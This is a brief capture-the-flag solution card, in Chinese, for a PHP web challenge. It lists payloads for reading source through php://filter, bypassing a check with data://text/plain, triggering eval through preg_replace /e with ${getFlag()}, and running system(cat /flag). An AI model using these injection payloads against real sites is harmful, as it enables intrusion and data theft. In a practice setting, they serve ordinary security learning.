# 20261117 WEB · [BJDCTF2020]ZJCTF，不过如此

## 题目

- 来源：PCHAL-2026-1363（Easy）
- 题型：WEB

## 信号

ZJCTF php://filter读next.php源码,data://text/plain过text检查

## 突破口

next.php用preg_replace /e,\S*=${getFlag()}触发eval

## 弯路 / 陷阱

cmd=system(cat /flag)得CTF2{uuid}

## 沉淀

> 由 `harvest.py` 自动落盘（做题时只记了信号/突破口/陷阱三行）。
> 复核时请补「为什么这样想」，这是本库唯一在意的东西。
